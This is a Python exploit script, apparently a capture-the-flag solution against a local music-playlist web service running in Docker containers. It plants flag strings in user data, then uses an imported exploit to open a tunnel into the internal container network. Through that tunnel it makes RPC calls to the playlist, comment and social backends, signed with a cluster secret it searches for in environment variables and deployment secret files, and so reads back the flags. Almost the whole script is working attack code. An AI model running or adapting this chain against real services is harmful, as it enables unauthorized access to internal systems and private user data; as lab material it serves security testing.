#!/usr/bin/env python3
import json, os, socket, struct, sys, time, glob
import requests
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import front_inprocess as radio, v2_inprocess as radio_v2

BASE = os.environ.get("RADIO_BASE", "http://127.0.0.1:8080")


def _find_secret():
    if os.environ.get("RADIO_SECRET"):
        return os.environ["RADIO_SECRET"].encode()
    if os.environ.get("RADIO_SECRET_FILE"):
        return open(os.environ["RADIO_SECRET_FILE"], "rb").read().strip()
    root = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    for pat in ("deploy/v*/secrets/cluster_secret", "dist/v*/secrets/cluster_secret"):
        for f in sorted(glob.glob(os.path.join(root, pat))):
            try:
                return open(f, "rb").read().strip()
            except OSError:
                pass
    raise RuntimeError("cluster_secret not found; set RADIO_SECRET_FILE")


SECRET = _find_secret()

def ip(name):
    import subprocess
    names = subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
    cand = [n for n in names if n.endswith("-%s-1" % name)]
    if not cand:
        raise RuntimeError("no running container ending in -%s-1" % name)
    out = subprocess.check_output(["docker", "inspect", "-f",
        "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}", cand[0]]).decode()
    return [x for x in out.split() if x.startswith("172")][0]

def post(path, js, s=None):
    s = s or requests.Session(); s.headers["Connection"] = "close"
    return s.post(BASE + path, json=js, timeout=10), s

def recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            break
        b += c
    return b

class T:
    def __init__(self, s): self.sB = s; self.first = True
    def connect(self, ip, port):
        pre = b"\xab" if self.first else b""
        self.first = False
        self.sB.sendall(pre + socket.inet_aton(ip) + struct.pack("!H", port))
        return recvn(self.sB, 1)
    def close_target(self):
        self.sB.sendall(b"\x00" * 56); time.sleep(0.2)

# ---- place flags FIRST (before the exploit locks the session cache) ----
s = requests.Session(); u = "e1_%d" % (int(time.time()) % 100000)
post("/register", {"username": u, "password": "p"})
post("/login", {"username": u, "password": "p"}, s)
r, _ = post("/playlists", {"title": "flag playlist", "description": "FLAG{f1_v2}"}, s); pid1 = r.json()["playlist_id"]

sa, sb = requests.Session(), requests.Session()
ua, ub = "a2_%d" % (int(time.time()) % 100000), "b2_%d" % (int(time.time()) % 100000)
post("/register", {"username": ua, "password": "p"}); post("/register", {"username": ub, "password": "p"})
post("/login", {"username": ua, "password": "p"}, sa); post("/login", {"username": ub, "password": "p"}, sb)
r, _ = post("/playlists", {"title": "pl"}, sa); pid2 = r.json()["playlist_id"]
post("/friends/invite", {"username": ua}, sb); post("/friends/accept", {"username": ub}, sa)
post("/playlists/%d/comments" % pid2, {"body": "FLAG{f2_v2}"}, sb)

sc = requests.Session(); uc = "c3_%d" % (int(time.time()) % 100000)
r, _ = post("/register", {"username": uc, "password": "p"}); uid3 = r.json()["user_id"]
post("/login", {"username": uc, "password": "p"}, sc)
post("/profile/me", {"about": "FLAG{f3_v2}"}, sc)
for _x in (s, sa, sb, sc): _x.close()
time.sleep(1.0)
print("flags placed", pid1, pid2, uid3, flush=True)

# ---- exploit v2 and read them via signed RPC ----
t = T(radio_v2.V2().run(radio_v2.SC2))
print("tunnel up", flush=True)
print("f1:", t.connect(ip("playlist"), 9003), flush=True)
body = radio.do_rpc(t, SECRET, 3, 3, struct.pack("<QQ", 0, pid1))
print("  ->", body[1+8+64:1+8+64+512].split(b"\x00")[0].decode())
t.close_target()

print("f2:", t.connect(ip("comment"), 9004), flush=True)
body = radio.do_rpc(t, SECRET, 4, 2, struct.pack("<QQ", 0, pid2))
cnt = struct.unpack("<H", body[1:3])[0]; off = 3
for i in range(cnt):
    e = body[off:off+8+8+256]; off += 8+8+256
    b = e[16:].split(b"\x00")[0].decode(errors="replace")
    if "FLAG{" in b:
        print("  ->", b)
t.close_target()

print("f3:", t.connect(ip("social"), 9002), flush=True)
body = radio.do_rpc(t, SECRET, 2, 7, struct.pack("<QQ", uid3, uid3))
print("  ->", body[1:1+512].split(b"\x00")[0].decode())
